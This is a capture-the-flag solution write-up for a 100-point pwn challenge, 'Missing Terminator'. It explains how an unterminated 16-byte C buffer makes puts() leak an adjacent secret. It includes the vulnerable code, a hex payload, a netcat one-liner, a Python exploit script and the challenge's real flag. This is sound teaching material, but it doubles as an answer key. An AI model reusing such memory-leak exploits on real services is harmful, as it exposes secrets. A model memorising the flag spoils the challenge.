# Missing Terminator — Solution

**Category:** Pwn | **Points:** 100 | **Type:** DynamicContainer (isolated TCP service, `fixture.c` provided)

## Flag

```
TAS{837767A8D0E5978606D181198147FBFBB98AEF1F273E6C51B89593CE732CE5C5}
```

---

## Vulnerability / Concept

**Missing NUL terminator → adjacent-memory info leak.**

C strings end at the first `0x00` byte. The engraver copies **up to 16 bytes** into a 16-byte `label` and never adds a terminating zero. Right after `label` in the same struct sits `secret`, which holds the flag. If all 16 label bytes are non-zero, `puts(s.label)` cannot find a terminator inside `label`. It keeps printing into `secret`, so the flag comes out.

### Vulnerable code (from `fixture.c`, reformatted)

```c
/* request line = ASCII hex, 2 chars per byte, decoded into data[], n = byte count */
for (i = 0; line[i] && line[i+1] && n < sizeof(data); i += 2) {
    unsigned int x;
    if (sscanf(line + i, "%2x", &x) != 1) return 0;
    data[n++] = (unsigned char)x;
}

struct { char label[16]; char secret[80]; } s;   // label @ +0, secret @ +16 (contiguous)
memset(&s, 0, sizeof(s));
strcpy(s.secret, flag);                          // flag placed right after label
if (n > 16) n = 16;
memcpy(s.label, data, n);                        // 16 bytes -> no room for '\0'
puts(s.label);                                   // reads label[0..15] then secret...
```

Memory after `memcpy` with 16 × `0x41`:

```
offset: 0                 16
        AAAAAAAAAAAAAAAA  TAS{...flag...}\0\0\0...
        |---- label ---|  |------ secret ------|
                ^ no '\0' here, so puts() keeps reading
```

---

## Step-by-step Procedure

1. **Read the protocol.** The request line is **hex-encoded bytes**: `41` becomes byte `0x41` (`A`). Send two hex characters per byte and end the line with a newline.
2. **Read the struct layout.** `label[16]` is immediately followed by `secret[80]`. Both are `char` arrays, so the compiler adds no padding between them. `secret` holds the flag.
3. **Fill `label` completely with non-zero bytes.** You need exactly 16 bytes, i.e. 32 hex chars. Extra bytes are cut to 16, which does no harm. Fewer than 16 leaves a zero from the `memset` inside `label`, and nothing leaks.
4. **Avoid `00` in the payload.** A zero byte would end `puts` early. Use printable bytes such as `0x41` so the output is easy to read.
5. **Connect**, read the banner `Send one request line`, and send `41414141414141414141414141414141\n`.
6. **Read the reply:** `AAAAAAAAAAAAAAAA` followed by the flag. Remove the first 16 characters.

---

## Key Insight

> `memcpy` copies bytes, not strings, so it never adds a `'\0'`. A buffer filled to its exact size is no longer a valid C string, and any string function reading it runs into the next field. Here the next field is the flag.

---

## Payload / Commands

### Exact payload (hex line, 32 chars = 16 bytes of `0x41`)

```
41414141414141414141414141414141
```

### Netcat one-liner

```bash
printf '41414141414141414141414141414141\n' | nc HOST PORT
# -> Send one request line
# -> AAAAAAAAAAAAAAAATAS{837767A8...}
```

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

s = socket.create_connection((HOST, PORT))
print("[*] Banner:", s.recv(1024).decode().strip())

payload = "41" * 16                       # 16 non-zero bytes -> label has no terminator
s.sendall((payload + "\n").encode())

resp = s.recv(4096).decode().strip()      # "AAAAAAAAAAAAAAAA" + flag
print("[+] Raw:", resp)
print("[+] Flag:", resp[16:])             # strip the 16 'A' padding
s.close()
```

Run: `python3 exploit.py HOST PORT`

---

## Verification

1. **Local test** (Linux/WSL):
   ```bash
   gcc -w -o mt fixture.c
   printf 'PCC{TEST}\n41414141414141414141414141414141\n' | ./mt
   # -> Send one request line
   # -> AAAAAAAAAAAAAAAAPCC{TEST}
   ```
   We ran this locally and the test flag leaked straight after the 16 `A`s.
2. **Live:** the leaked text after the 16 `A`s is
   `TAS{837767A8D0E5978606D181198147FBFBB98AEF1F273E6C51B89593CE732CE5C5}`, which has 64 uppercase hex characters inside the braces.
3. Sending 15 bytes (30 hex chars) prints only `AAAAAAAAAAAAAAA`. This confirms the leak depends on filling all 16 bytes.
4. Submit the flag on the platform. A correct flag is accepted at once.
